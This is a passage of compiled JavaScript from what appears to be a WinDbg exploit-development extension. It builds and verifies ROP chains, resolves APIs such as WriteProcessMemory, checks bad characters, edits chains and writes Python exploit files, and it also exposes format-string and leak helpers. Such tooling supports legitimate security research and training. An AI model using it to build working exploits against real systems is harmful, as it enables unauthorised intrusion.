          Anchor: (_b = (_a2 = candidate.anchor) == null ? void 0 : _a2.symbol) != null ? _b : "",
          Delta: candidate.anchor ? hex32(candidate.anchor.delta) : "",
          "Slot bytes": candidate.slotPayloadSafe ? "safe" : "contains badchar",
          "Address evidence": candidate.exportRvaVerified ? "validated" : "incomplete",
          Recommendation: candidate.recommendation
        };
      });
      if (rows.length === 0) {
        rows.push({
          Strategy: "neither",
          State: "DISCOVERED",
          Owner: "",
          Slot: "",
          Pointer: "",
          Anchor: "",
          Delta: "",
          "Slot bytes": "",
          "Address evidence": "",
          Recommendation: "No direct IAT slot or same-image exact-export anchor was established."
        });
      }
      renderRows("ROP API Resolution Planner", rows);
      const warnings = snapshot.candidates.filter((candidate) => !candidate.slotPayloadSafe).map((candidate) => `${candidate.strategy} slot ${hex32(candidate.slot)} contains a forbidden byte; this does not rule out dynamic address construction.`);
      setResult({ command: "rop.api_plan", args: { target, badchars }, success: snapshot.candidates.length > 0, findings: [snapshot], warnings, errors: [] });
      return toDxResult("ROP API Resolution Planner", rows);
    };
    const executeRopApiBuild = (...args) => {
      var _a, _b, _c;
      if (args.length === 1 && args[0] === "help") return helperHelp("rop.api_build");
      const options = isPlainObject(args[0]) ? args[0] : {
        target: args[0],
        badchars: args[1],
        continuation: args[2],
        preserve: args[3],
        maxGadgets: args[4],
        owner: args[5],
        anchor: args[6]
      };
      const target = typeof options.target === "string" ? options.target.trim() : "";
      const badchars = parseBadcharsOption(options.badchars);
      const output = typeof options.output === "string" ? options.output : "eax";
      const preserve = Array.isArray(options.preserve) ? options.preserve.filter((value) => typeof value === "string") : typeof options.preserve === "string" ? options.preserve.split(/[\s,]+/).filter(Boolean) : [];
      const maxGadgets = options.maxGadgets !== void 0 ? Number(options.maxGadgets) : 12;
      const continuation = options.continuation !== void 0 ? Number(options.continuation) : void 0;
      const requestedOwner = typeof options.owner === "string" ? options.owner.trim().toLowerCase() : "";
      const requestedAnchor = typeof options.anchor === "string" ? options.anchor.trim().toLowerCase() : "";
      if (!target) {
        const rows2 = [{ Error: 'rop.api_build requires target and continuation, e.g. rop.api_build("KERNEL32!WriteProcessMemory", "00 0A 0D", 0x10001000, "ecx").' }];
        renderRows("ROP API Resolution Builder", rows2);
        return toDxResult("ROP API Resolution Builder", rows2);
      }
      if (!currentRopCorpus) {
        const rows2 = [{ Error: NO_ROP_CORPUS_MESSAGE }];
        renderRows("ROP API Resolution Builder", rows2);
        return toDxResult("ROP API Resolution Builder", rows2);
      }
      const stale = staleCorpusGuard("ROP API Resolution Builder", "rop.api_build");
      if (stale) return stale;
      const snapshot = sc.api_plan(target, badchars);
      if (snapshot.error) {
        const rows2 = [{ Error: snapshot.error }];
        renderRows("ROP API Resolution Builder", rows2);
        return toDxResult("ROP API Resolution Builder", rows2);
      }
      const matchesName = (actual, requested) => actual.toLowerCase().replace(/\.dll$/, "") === requested.replace(/\.dll$/, "");
      const constrainedCandidates = snapshot.candidates.filter((candidate) => {
        var _a2;
        return (!requestedOwner || matchesName(candidate.ownerModule, requestedOwner)) && (!requestedAnchor || ((_a2 = candidate.anchor) == null ? void 0 : _a2.symbol.toLowerCase()) === requestedAnchor);
      });
      if ((requestedOwner || requestedAnchor) && constrainedCandidates.length === 0) {
        const rows2 = [{ Error: `No Phase 1 candidate matches owner="${requestedOwner || "*"}" anchor="${requestedAnchor || "*"}".` }];
        renderRows("ROP API Resolution Builder", rows2);
        return toDxResult("ROP API Resolution Builder", rows2);
      }
      const globalFailures = [];
      if (continuation === void 0) globalFailures.push("A concrete continuation address is required after the final RET.");
      else if (!dwordIsByteSafe(BigInt(continuation), badchars)) globalFailures.push("Continuation address contains a forbidden byte.");
      if (output.toLowerCase() !== "eax") globalFailures.push("Phase 2 currently supports EAX output only.");
      const selected = buildBestApiResolution(currentRopCorpus, constrainedCandidates, { output, preserve, maxGadgets, badchars, continuation });
      if (!selected.candidate || !selected.plan) {
        const rows2 = selected.attempts.map((attempt) => {
          var _a2, _b2;
          return {
            Error: `${attempt.candidate.strategy} ${(_b2 = (_a2 = attempt.candidate.anchor) == null ? void 0 : _a2.symbol) != null ? _b2 : attempt.candidate.target.symbol}: ${attempt.rejectionReasons.join(" ")}`
          };
        });
        if (rows2.length === 0) rows2.push({ Error: "No address-validated Phase 1 resolution candidate is available. Run rop.api_plan to inspect unresolved imports, thunks, or forwarding." });
        renderRows("ROP API Resolution Builder", rows2);
        setResult({ command: "rop.api_build", args: { target, output, preserve, maxGadgets, badchars, continuation }, success: false, findings: [{ snapshot, attempts: selected.attempts }], warnings: rows2.map((row) => row.Error), errors: [] });
        return toDxResult("ROP API Resolution Builder", rows2);
      }
      const plan = selected.plan;
      section("ROP API Resolution Builder (Phase 2)");
      info(`Strategy: ${selected.candidate.strategy} | Output: ${output.toUpperCase()} | Expected: ${plan.expectedOutput !== void 0 ? hex32(plan.expectedOutput) : "unavailable"}`);
      info(`State: ${plan.state} \u2014 static composition only; CHAIN_VERIFIED requires debugger execution through rop.prove.`);
      for (const note of plan.notes) info(note);
      if (globalFailures.length > 0) {
        warn("Global constraints:");
        for (const reason of globalFailures) warn(`  ${reason}`);
      }
      for (const reason of plan.unsatisfied.filter((reason2) => !globalFailures.includes(reason2))) warn(reason);
      if (plan.clobbers.length > 0) warn(`Clobbers: ${plan.clobbers.join(", ")}`);
      const rejected = selected.attempts.filter((attempt) => attempt.rejectionReasons.length > 0);
      if (rejected.length > 0) {
        info(`Candidate evaluation: ${selected.attempts.length} considered; ${rejected.length} rejected.`);
        const groups = /* @__PURE__ */ new Map();
        for (const attempt of rejected) {
          const label = (_b = (_a = attempt.candidate.anchor) == null ? void 0 : _a.symbol) != null ? _b : attempt.candidate.target.symbol;
          for (const reason of attempt.rejectionReasons.filter((reason2) => !globalFailures.includes(reason2))) {
            groups.set(reason, [...(_c = groups.get(reason)) != null ? _c : [], label]);
          }
        }
        for (const [reason, labels] of groups) {
          const examples = labels.slice(0, 3).join(", ");
          const suffix = labels.length > 3 ? `, +${labels.length - 3} more` : "";
          warn(`${reason} (${labels.length} candidate${labels.length === 1 ? "" : "s"}: ${examples}${suffix})`);
        }
      }
      const rows = plan.steps.map((step, index) => {
        var _a2;
        return {
          Index: String(index),
          Type: step.kind,
          Value: step.address !== void 0 ? hex32(step.address) : step.value !== void 0 ? hex32(BigInt(step.value)) : (_a2 = step.placeholder) != null ? _a2 : "",
          Meaning: step.comment
        };
      });
      if (rows.length === 0) rows.push({ Index: "", Type: "none", Value: "", Meaning: plan.unsatisfied.join(" ") || "No chain constructed." });
      if (plan.state === "CHAIN_CONSTRUCTED") {
        section("Python \u2014 API Resolution Fragment");
        info(`# Resolves ${selected.candidate.target.module}!${selected.candidate.target.symbol} into EAX; it does not construct or invoke the API call frame.`);
        info(`# Expected EAX: ${plan.expectedOutput !== void 0 ? hex32(plan.expectedOutput) : "unknown"}`);
        if (plan.clobbers.length > 0) info(`# Clobbers: ${plan.clobbers.join(", ")}`);
        for (const line of formatChainPython({ steps: plan.steps }, getPointerSize())) print(line);
      }
      renderRows("ROP API Resolution Builder", rows);
      setResult({
        command: "rop.api_build",
        args: { target, output, preserve, maxGadgets, badchars, continuation, owner: requestedOwner || void 0, anchor: requestedAnchor || void 0 },
        success: plan.state === "CHAIN_CONSTRUCTED",
        findings: [{ snapshot, candidate: selected.candidate, plan, attempts: selected.attempts }],
        warnings: [...plan.unsatisfied, ...rejected.flatMap((attempt) => attempt.rejectionReasons)],
        errors: []
      });
      return toDxResult("ROP API Resolution Builder", rows);
    };
    const executeRopGenerate = createRopGenerateCommand({
      help: helperHelp,
      getCorpus: () => currentRopCorpus,
      noCorpusMessage: NO_ROP_CORPUS_MESSAGE,
      staleCorpusGuard,
      findIat: (name) => {
        var _a, _b;
        return (_b = (_a = api.sc) == null ? void 0 : _a.iat_find) == null ? void 0 : _b.call(_a, name);
      },
      parseBadcharsOption,
      executeCommand: (name, options) => registry.execute(name, options),
      buildStableAddressPredicate,
      getEipOffset: () => cachedEipOffset,
      renderRows,
      setResult,
      saveProofInput: (input) => {
        lastGeneratedProofInput = input;
      },
      emitNextSteps
    });
    const executeRopProve = createRopProveCommand({
      adapter: new WinDbgProofAdapter(),
      store: proofSessionStore,
      getDefaultInput: () => lastGeneratedProofInput,
      getCorpus: () => currentRopCorpus,
      writeText: writeProofText,
      help: helperHelp,
      renderRows,
      setResult
    });
    const executeRopVerify = (...args) => {
      var _a, _b, _c, _d, _e, _f;
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.verify");
      }
      const options = isPlainObject(args[0]) ? args[0] : { chain: typeof args[0] === "string" ? args[0] : void 0, badchars: args[1], api: args[2] };
      const badchars = parseBadcharsOption((_b = options.badchars) != null ? _b : (_a = lastResult == null ? void 0 : lastResult.args) == null ? void 0 : _a.badchars);
      const pointerSize = getPointerSize();
      const wordLabel = pointerSize === 8 ? "QWORDs" : "DWORDs";
      let steps;
      let sourceLabel;
      if (typeof options.chain === "string" && options.chain.trim().length > 0) {
        steps = parseManualChain(options.chain, pointerSize);
        sourceLabel = `manual chain (${steps.length} ${wordLabel})`;
      } else if ((lastResult == null ? void 0 : lastResult.command) === "rop.generate" && lastResult.success && lastResult.findings.length > 0) {
        const genResult = lastResult.findings[0];
        const chainPlan = genResult.chain;
        if ((chainPlan == null ? void 0 : chainPlan.steps) && chainPlan.steps.length > 0) {
          steps = chainPlan.steps;
          sourceLabel = `last rop.generate result (${steps.length} ${wordLabel})`;
        } else {
          const rows2 = [{ Error: "Last rop.generate did not produce a complete chain. Supply a manual chain or re-run rop.generate." }];
          renderRows("Chain Verifier", rows2);
          return toDxResult("Chain Verifier", rows2);
        }
      } else {
        const rows2 = [{ Error: 'No chain to verify. Run rop.generate first, or pass {chain: "ADDR1 ADDR2 ..."}' }];
        renderRows("Chain Verifier", rows2);
        return toDxResult("Chain Verifier", rows2);
      }
      const api_name = options.api ? String(options.api) : (lastResult == null ? void 0 : lastResult.command) === "rop.generate" ? String((_d = (_c = lastResult.args) == null ? void 0 : _c.resolvedApi) != null ? _d : "") || void 0 : void 0;
      const report = verifyChain({
        steps,
        badchars,
        api: api_name,
        corpus: currentRopCorpus != null ? currentRopCorpus : void 0,
        expectedArgCount: options.expectedArgCount ? Number(options.expectedArgCount) : void 0,
        pointerSize
      });
      section(`Chain Verifier \u2014 ${sourceLabel}`);
      section("Static Analysis");
      info(`${wordLabel}: ${report.static.dwordCount}  |  Stack: ${report.static.totalStackBytes} bytes  |  Alignment: ${report.static.alignment}`);
      if (report.static.badcharHits.length > 0) {
        error(`Bad character violations: ${report.static.badcharHits.length}`);
        for (const hit of report.static.badcharHits) {
          error(`  [${hit.stepIndex}] ${hit.dwordHex} \u2014 byte ${hit.bytePosition} = 0x${hit.byte.toString(16).padStart(2, "0")} @ offset ${hit.byteOffset} \u2014 ${hit.comment}`);
        }
      } else if (badchars.length > 0) {
        info("Bad characters: CLEAN \u2014 no violations found");
      }
      if (report.static.unresolvedPlaceholders.length > 0) {
        warn(`Unresolved placeholders: ${report.static.unresolvedPlaceholders.length}`);
        for (const p of report.static.unresolvedPlaceholders) {
          warn(`  [${p.stepIndex}] ${p.placeholder} @ offset ${p.byteOffset} \u2014 ${p.comment}`);
        }
      }
      if (report.static.frameCheck) {
        const fc = report.static.frameCheck;
        if (fc.status === "ok") {
          info(`Frame check: ${fc.detail}`);
        } else if (fc.status === "not_checked") {
          warn(`Frame check: ${fc.detail}`);
        } else if (fc.status === "unknown_api") {
          warn(`Frame check: ${fc.detail}`);
        } else {
          error(`Frame check FAILED: ${fc.detail}`);
        }
      }
      for (const a of report.static.assumptions) {
        info(`  Assumption: ${a}`);
      }
      section("Runtime Trace");
      if (!report.runtime.available) {
        warn((_e = report.runtime.reason) != null ? _e : "Runtime trace unavailable");
      } else {
        info("ESP+Off  | DWORD      | Action                                           | Side Effects");
        info("---------|------------|--------------------------------------------------|---------------------------");
        for (const t of report.runtime.trace) {
          const espCol = `ESP+${t.espOffset.toString(16).padStart(4, "0").toUpperCase()}`;
          const effects = t.sideEffects.length > 0 ? t.sideEffects.join("; ") : "";
          info(`${espCol.padEnd(9)}| ${t.dwordHex.padEnd(11)}| ${t.action.substring(0, 49).padEnd(49)}| ${effects}`);
          for (const note of t.notes) {
            info(`         |            |   ${note}`);
          }
        }
        section("Final Register State");
        const regs = report.runtime.finalRegisters;
        const regOrder = ["eax", "ebx", "ecx", "edx", "esi", "edi", "ebp", "esp"];
        for (const reg of regOrder) {
          if (regs[reg] !== void 0 && regs[reg] !== "?") {
            info(`  ${reg.toUpperCase()} = ${regs[reg]}`);
          }
        }
        if (report.runtime.registerClobbers.length > 0) {
          section("Register Clobber Warnings");
          for (const c of report.runtime.registerClobbers) {
            warn(`  ${c}`);
          }
        }
        if (report.runtime.semanticGaps.length > 0) {
          section("Semantic Model Gaps");
          for (const gapNote of report.runtime.semanticGaps) {
            warn(`  ${gapNote}`);
          }
        }
        for (const a of report.runtime.assumptions) {
          info(`  Assumption: ${a}`);
        }
      }
      const hasNotChecked = ((_f = report.static.frameCheck) == null ? void 0 : _f.status) === "not_checked";
      const staticStatus = !report.static.valid ? "FAIL" : hasNotChecked ? "INCOMPLETE" : "PASS";
      const runtimeStatus = report.runtime.available ? report.runtime.registerClobbers.length > 0 || report.runtime.semanticGaps.length > 0 ? "WARN" : "OK" : "N/A";
      const rows = [{
        Source: sourceLabel,
        DWORDs: String(report.static.dwordCount),
        Stack: `${report.static.totalStackBytes} bytes`,
        Badchars: report.static.badcharHits.length > 0 ? `${report.static.badcharHits.length} VIOLATION(S)` : badchars.length > 0 ? "clean" : "not checked",
        Placeholders: String(report.static.unresolvedPlaceholders.length),
        Static: staticStatus,
        Runtime: runtimeStatus
      }];
      renderRows("Chain Verifier", rows);
      setResult({
        command: "rop.verify",
        args: options,
        success: report.static.valid && !hasNotChecked,
        findings: [report],
        warnings: report.static.badcharHits.map((h) => `Badchar 0x${h.byte.toString(16).padStart(2, "0")} in ${h.dwordHex} at step ${h.stepIndex}`),
        errors: []
      });
      emitNextSteps("rop.verify", report.static.valid);
      return toDxResult("Chain Verifier", rows);
    };
    const executeCorpusRescan = (...args) => {
      if (args.length === 1 && args[0] === "help") return helperHelp("rop.corpus.rescan");
      if (corpusModules.length === 0) {
        const rows = [{ Error: "No modules to rescan. Run rop.scan_live first to build a corpus." }];
        renderRows("Corpus Rescan", rows);
        setResult({ command: "rop.corpus.rescan", args: {}, success: false, findings: [], warnings: [], errors: ["No modules to rescan."] });
        return toDxResult("Corpus Rescan", rows);
      }
      const requestedModules = typeof args[0] === "string" ? args[0].split(/[\s,]+/).filter(Boolean) : Array.isArray(args[0]) ? args[0].map(String).filter(Boolean) : void 0;
      const modulesToScan = requestedModules != null ? requestedModules : corpusModules.map((m) => m.name);
      section("Corpus Rescan");
      info(`Rescanning ${modulesToScan.length} module(s): ${modulesToScan.join(", ")}`);
      return scanLiveCorpus(
        modulesToScan,
        { badchars: corpusBadchars && corpusBadchars.length > 0 ? [...corpusBadchars] : void 0 },
        false
      );
    };
    const executeRopEquiv = (...args) => {
      var _a, _b, _c;
      if (args.length === 1 && args[0] === "help") return helperHelp("rop.equiv");
      if (!currentRopCorpus) {
        const rows2 = [{ Error: NO_ROP_CORPUS_MESSAGE }];
        renderRows("Value Recipes", rows2);
        setResult({ command: "rop.equiv", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
        return toDxResult("Value Recipes", rows2);
      }
      const equivStale = staleCorpusGuard("Value Recipes", "rop.equiv");
      if (equivStale) return equivStale;
      const options = isPlainObject(args[0]) ? args[0] : { register: args[0], value: args[1], badchars: args[2], preserve: args[3] };
      const pointerSize = getPointerSize();
      const register2 = typeof options.register === "string" ? options.register.trim().toLowerCase() : pointerSize === 8 ? "rax" : "eax";
      const value = (_a = parseWordArg(options.value, pointerSize)) != null ? _a : pointerSize === 8 ? BigInt(0) : 0;
      const valueHex = hexWord(value, pointerSize);
      const badchars = parseBadcharsOption(options.badchars);
      const preserve = Array.isArray(options.preserve) ? options.preserve.filter((v) => typeof v === "string") : typeof options.preserve === "string" ? options.preserve.split(/[\s,]+/).filter(Boolean) : [];
      const recipes = solveAllRecipes(
        currentRopCorpus,
        register2,
        value,
        badchars,
        preserve,
        buildStableAddressPredicate(),
        pointerSize
      );
      section(`Value Recipes: ${register2.toUpperCase()} = ${valueHex}`);
      if (recipes.length === 0) {
        warn("No viable recipe found for this value/register/badchar combination.");
      }
      const rows = recipes.map((recipe, i) => {
        var _a2;
        const gadgetAddrs = recipe.steps.filter((s) => s.kind === "gadget" && s.address !== void 0).map((s) => hexWord(s.address, pointerSize)).join(" \u2192 ");
        return {
          "#": `${i + 1}`,
          Recipe: recipe.recipe,
          Stack: `${recipe.stackBytes}`,
          Scratch: (_a2 = recipe.scratchRegister) != null ? _a2 : "-",
          Clobbers: recipe.clobbers.join(", "),
          Gadgets: gadgetAddrs
        };
      });
      if (rows.length === 0) rows.push({ "#": "", Recipe: "none", Stack: "", Scratch: "", Clobbers: "", Gadgets: "" });
      for (const recipe of recipes) {
        info(`\u2500\u2500 ${recipe.recipe} (${recipe.stackBytes} bytes) \u2500\u2500`);
        for (const step of recipe.steps) {
          const word = step.kind === "gadget" ? hexWord(step.address, pointerSize) : (_c = step.placeholder) != null ? _c : hexWord((_b = step.valueBig) != null ? _b : step.value, pointerSize);
          print(`  ${word}  # ${step.comment}`);
        }
      }
      renderRows("Value Recipes", rows);
      setResult({
        command: "rop.equiv",
        args: { register: register2, value: valueHex, badchars, preserve },
        success: recipes.length > 0,
        findings: recipes,
        warnings: [],
        errors: []
      });
      return toDxResult("Value Recipes", rows);
    };
    const executeRopBuild = (...args) => {
      var _a, _b;
      if (args.length === 1 && args[0] === "help") return helperHelp("rop.build");
      if (!currentRopCorpus) {
        const rows = [{ Error: NO_ROP_CORPUS_MESSAGE }];
        renderRows("ROP Build", rows);
        setResult({ command: "rop.build", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
        return toDxResult("ROP Build", rows);
      }
      const buildStale = staleCorpusGuard("ROP Build", "rop.build");
      if (buildStale) return buildStale;
      const options = isPlainObject(args[0]) ? args[0] : { api: args[0], module: args[1], badchars: args[2], path: args[3] };
      const badchars = parseBadcharsOption(options.badchars);
      const outputPath = typeof options.path === "string" ? options.path.trim() : void 0;
      const entrySkew = Number((_a = options.entrySkew) != null ? _a : 0);
      const genResult = executeRopGenerate(__spreadProps(__spreadValues({}, options), {
        badchars,
        entrySkew
      }));
      if (outputPath && (lastResult == null ? void 0 : lastResult.success) && lastResult.findings.length > 0) {
        const findings = lastResult.findings[0];
        const python = findings.python;
        if (python && python.length > 0) {
          try {
            writeProofText(outputPath, python.join("\n") + "\n");
            info(`Python exploit written to: ${outputPath}`);
          } catch (err) {
            warn(`Failed to write file: ${err instanceof Error ? err.message : String(err)}`);
          }
        }
      }
      emitNextSteps("rop.build", (_b = lastResult == null ? void 0 : lastResult.success) != null ? _b : false);
      return genResult;
    };
    const executeRopChainEdit = (...args) => {
      if (args.length === 1 && args[0] === "help") return helperHelp("rop.chain_edit");
      const options = isPlainObject(args[0]) ? args[0] : { step: args[0], address: args[1] };
      const stepIndex = Number(options.step);
      const newAddress = Number(options.address);
      if (!Number.isFinite(stepIndex) || !Number.isFinite(newAddress)) {
        const rows2 = [{ Status: "ERROR", Detail: "Usage: rop.chain_edit(stepIndex, newGadgetAddress). Both must be numeric." }];
        renderRows("ROP Chain Edit", rows2);
        return toDxResult("ROP Chain Edit", rows2);
      }
      if (!lastResult || !(lastResult.command === "rop.generate" || lastResult.command === "rop.chain_edit") || !lastResult.success || lastResult.findings.length === 0) {
        const rows2 = [{ Status: "ERROR", Detail: "No prior rop.generate or rop.chain_edit result to edit. Run rop.generate first." }];
        renderRows("ROP Chain Edit", rows2);
        return toDxResult("ROP Chain Edit", rows2);
      }
      const genFindings = lastResult.findings[0];
      const chainPlan = genFindings.chain;
      if (!chainPlan || !chainPlan.steps || chainPlan.steps.length === 0) {
        const rows2 = [{ Status: "ERROR", Detail: "Last rop.generate produced no chain steps." }];
        renderRows("ROP Chain Edit", rows2);
        return toDxResult("ROP Chain Edit", rows2);
      }
      if (stepIndex < 0 || stepIndex >= chainPlan.steps.length) {
        const rows2 = [{ Status: "ERROR", Detail: `Step index ${stepIndex} out of range (0..${chainPlan.steps.length - 1}).` }];
        renderRows("ROP Chain Edit", rows2);
        return toDxResult("ROP Chain Edit", rows2);
      }
      const oldStep = chainPlan.steps[stepIndex];
      if (oldStep.kind !== "gadget") {
        const rows2 = [{ Status: "ERROR", Detail: `Step ${stepIndex} is a value slot ("${oldStep.comment}"), not a gadget. Use a gadget step index.` }];
        renderRows("ROP Chain Edit", rows2);
        return toDxResult("ROP Chain Edit", rows2);
      }
      const oldAddress = oldStep.address;
      const oldComment = oldStep.comment;
      chainPlan.steps[stepIndex] = __spreadProps(__spreadValues({}, oldStep), { address: BigInt(newAddress >>> 0) });
      let newComment = oldStep.comment;
      const editWarnings = [];
      let newGadgetEffectsInfo;
      if (currentRopCorpus) {
        const newGadget = currentRopCorpus.gadgets.find((g) => g.locations.some((loc) => loc.virtualAddress === newAddress >>> 0));
        if (newGadget) {
          const seq = newGadget.instructions.map((i) => i.normalizedText || i.originalText).join(" ; ");
          newComment = seq;
          chainPlan.steps[stepIndex].comment = newComment;
          const effects = gadgetEffects(newGadget);
          newGadgetEffectsInfo = effects;
          if (!effects.safe) editWarnings.push(`New gadget is unsafe: ${effects.reason}`);
          if (effects.clobbers.length > 0) editWarnings.push(`New gadget clobbers: ${effects.clobbers.join(", ")}`);
        } else {
          editWarnings.push("New address not found in corpus \u2014 cannot verify side effects.");
        }
      }
      const badchars = corpusBadchars != null ? corpusBadchars : [];
      const newAddrSafe = badchars.length > 0 ? dwordIsByteSafe(BigInt(newAddress >>> 0), badchars) : true;
      if (!newAddrSafe) editWarnings.push("New gadget address contains badchar bytes!");
      const pythonLines = formatChainPython(chainPlan, getPointerSize());
      const newFindings = __spreadProps(__spreadValues({}, genFindings), { chain: chainPlan, python: pythonLines });
      lastResult.findings[0] = newFindings;
      const rows = [
        {
          Status: "EDITED",
          Step: String(stepIndex),
          OldAddress: oldAddress !== void 0 ? hex32(oldAddress) : "?",
          NewAddress: hex32(BigInt(newAddress >>> 0)),
          OldSequence: oldComment,
          NewSequence: newComment,
          AddrSafe: newAddrSafe ? "ok" : "BAD",
          ChainSteps: `${chainPlan.steps.length} total`
        }
      ];
      renderRows("ROP Chain Edit", rows);
      for (const w of editWarnings) warn(w);
      setResult({ command: "rop.chain_edit", args: { step: stepIndex, address: newAddress }, success: true, findings: [newFindings], warnings: editWarnings, errors: [] });
      return toDxResult("ROP Chain Edit", rows);
    };
    const executeRopMemoryPlan = (...args) => {
      var _a, _b;
      if (args.length === 1 && args[0] === "help") return helperHelp("rop.memory_plan");
      const options = isPlainObject(args[0]) ? args[0] : { base: args[0] };
      const baseOffset = Number((_a = options.base) != null ? _a : 0);
      let steps;
      let sourceLabel = "none";
      if ((lastResult == null ? void 0 : lastResult.command) === "rop.generate" || (lastResult == null ? void 0 : lastResult.command) === "rop.chain_edit") {
        const findings = lastResult.findings[0];
        const chain = findings == null ? void 0 : findings.chain;
        if ((chain == null ? void 0 : chain.steps) && chain.steps.length > 0) {
          steps = chain.steps;
          sourceLabel = lastResult.command;
        }
      }
      if (!steps) {
        const rows2 = [{ Status: "ERROR", Detail: "No chain available. Run rop.generate or rop.build first." }];
        renderRows("ROP Memory Plan", rows2);
        return toDxResult("ROP Memory Plan", rows2);
      }
      const badchars = corpusBadchars != null ? corpusBadchars : [];
      const rows = [];
      for (let i = 0; i < steps.length; i++) {
        const step = steps[i];
        const offset = baseOffset + i * 4;
        const offsetHex = `+0x${offset.toString(16).padStart(4, "0").toUpperCase()}`;
        let hexValue;
        let role;
        if (step.kind === "gadget") {
          hexValue = step.address !== void 0 ? hex32(step.address) : "????????";
          role = "gadget";
        } else if (step.placeholder) {
          hexValue = step.placeholder;
          role = "placeholder";
        } else {
          hexValue = step.value !== void 0 ? hex32(BigInt(step.value >>> 0)) : "????????";
          const comment = ((_b = step.comment) != null ? _b : "").toLowerCase();
          if (comment.includes("junk") || comment.includes("side effect")) role = "filler";
          else if (comment.includes("padding") || comment.includes("ret ")) role = "retN pad";
          else role = "value";
        }
        let safe = "\u2014";
        if (badchars.length > 0 && step.kind === "gadget" && step.address !== void 0) {
          safe = dwordIsByteSafe(step.address, badchars) ? "ok" : "BAD";
        } else if (badchars.length > 0 && step.kind === "value" && step.value !== void 0 && !step.placeholder) {
          safe = dwordIsByteSafe(BigInt(step.value >>> 0), badchars) ? "ok" : "BAD";
        }
        rows.push({
          "#": String(i),
          Offset: offsetHex,
          Hex: hexValue,
          Role: role,
          Badchar: safe,
          Comment: step.comment
        });
      }
      const totalBytes = steps.length * 4;
      section("ROP Memory Plan");
      info(`Source: ${sourceLabel} | ${steps.length} DWORDs | ${totalBytes} bytes (0x${totalBytes.toString(16).toUpperCase()})`);
      if (baseOffset !== 0) info(`Base offset: +0x${baseOffset.toString(16).toUpperCase()}`);
      const keys = ["#", "Offset", "Hex", "Role", "Badchar", "Comment"];
      table(keys.map((k) => ({ key: k, header: k })), rows);
      const badCount = rows.filter((r) => r.Badchar === "BAD").length;
      if (badCount > 0) warn(`${badCount} DWORD(s) contain badchar bytes.`);
      setResult({ command: "rop.memory_plan", args: { base: baseOffset }, success: true, findings: rows, warnings: badCount > 0 ? [`${badCount} DWORD(s) contain badchar bytes.`] : [], errors: [] });
      return toDxResult("ROP Memory Plan", rows);
    };
    for (const command2 of registry.getAll()) {
      api[command2.name] = (...args) => {
        return invoke(command2.name, args);
      };
    }
    api.rop = {
      find: (...args) => {
        if (args.length === 1 && args[0] === "help") {
          return helperHelp("rop.find");
        }
        return invoke("rop", args);
      },
      scan: executeRopScan,
      scan_live: executeRopScanLive,
      corpus: {
        export: executeCorpusExport,
        report: executeCorpusReport,
        import: executeCorpusImport,
        validate: executeCorpusValidate,
        lookup: executeCorpusLookup,
        rescan: executeCorpusRescan
      },
      query: executeRopQuery,
      capabilities: executeRopCapabilities,
      plan: executeRopPlan,
      emit: executeRopEmit,
      synthesize: executeRopSynthesize,
      export: executeRopExport,
      pivots: executeRopPivots,
      chain: executeRopChain,
      construct: executeRopConstruct,
      setup: executeRopSetup,
      chain_vp: executeRopChainVp,
      chain_wpm: executeRopChainWpm,
      chain_va: executeRopChainVa,
      frame_vp: executeRopFrameVp,
      frame_wpm: executeRopFrameWpm,
      frame_va: executeRopFrameVa,
      frame_write: executeRopFrameWrite,
      slot_call: executeRopSlotCall,
      api_plan: executeRopApiPlan,
      api_build: executeRopApiBuild,
      generate: executeRopGenerate,
      verify: executeRopVerify,
      prove: executeRopProve,
      equiv: executeRopEquiv,
      build: executeRopBuild,
      gadget_info: executeRopGadgetInfo,
      chain_edit: executeRopChainEdit,
      memory_plan: executeRopMemoryPlan
    };
    api.leak = {
      classify: (...args) => {
        if (args.length === 1 && args[0] === "help") return helperHelp("leak.classify");
        return invoke("leak_classify", args);
      },
      scan: (...args) => {
        if (args.length === 1 && args[0] === "help") return helperHelp("leak.scan");
        return invoke("leak_scan", args);
      },
      analyze: (...args) => {
        if (args.length === 1 && args[0] === "help") return helperHelp("leak.analyze");
        return invoke("leak_analyze", args);
      },
      base: (...args) => {
        if (args.length === 1 && args[0] === "help") return helperHelp("leak.base");
        return invoke("leak_base", args);
      }
    };
    api.rop_find = (...args) => invoke("rop", args);
    api.exploit = {
      state: executeExploitState,
      clear: executeExploitClear
    };
    api.pattern = {
      create: (...args) => invoke("pattern_create", args),
      offset: (...args) => invoke("pattern_offset", args)
    };
    api.seh = {
      visualize: (...args) => invoke("seh", args)
    };
    api.fmt = {
      build: (...args) => invoke("fmt_build", args),
      offset: (...args) => invoke("fmt_offset", args),
      inspect: (...args) => {
        if (args.length === 1 && args[0] === "help") return helperHelp("fmt.inspect");
        return invoke("fmt_inspect", args);
      }
    };
    api.str = {
      read: (...args) => {
        invoke("str_read", args.length === 0 ? args : [commandAddress(args[0]), ...args.slice(1)]);
        return lastResult == null ? void 0 : lastResult.findings[0];
      },
      find: (...args) => {
        invoke("str_find", args);
        return lastResult == null ? void 0 : lastResult.findings;
      },
      refs: (...args) => {
        const target = typeof args[0] === "string" && /^(0x)?[0-9a-f`]+$/i.test(args[0].trim()) ? commandAddress(args[0]) : args[0];
        invoke("str_refs", args.length === 0 ? args : [target, ...args.slice(1)]);
        return lastResult == null ? void 0 : lastResult.findings;
      },
      bytes: (...args) => {
        invoke("str_bytes", args);
        return lastResult == null ? void 0 : lastResult.findings[0];
      }
    };
    api.last_result = () => lastResult;
    api.version = (...args) => {
      if (args.length === 1 && args[0] === "help") {
        return invoke("version", args);
      }
      invoke("version", []);
      return getVersionInfo();
    };
    api.last_summary = () => {
      if (!lastResult) {
        return {
          success: false,
          command: "",
          warnings: 0,
          errors: 0,
          findings: 0
        };
      }
      return {
        success: lastResult.success,
        command: lastResult.command,
        warnings: lastResult.warnings.length,
        errors: lastResult.errors.length,
        findings: lastResult.findings.length
      };
    };
    api.clear_last_result = () => {
      lastResult = void 0;
      return true;
    };
    api.sc = sc;
    const analysisAddress = (value) => {
      if (typeof value === "bigint" && value >= BigInt(0)) return value;
      if (typeof value === "number" && Number.isInteger(value) && value >= 0) return BigInt(value);
      if (typeof value === "string" && /^(0x)?[0-9a-f`]+$/i.test(value.trim())) {
        return BigInt(`0x${value.trim().replace(/^0x/i, "").replace(/`/g, "")}`);
      }
      throw new Error("Address must be a non-negative integer, bigint, or hex string.");
    };
    const commandAddress = (value) => {
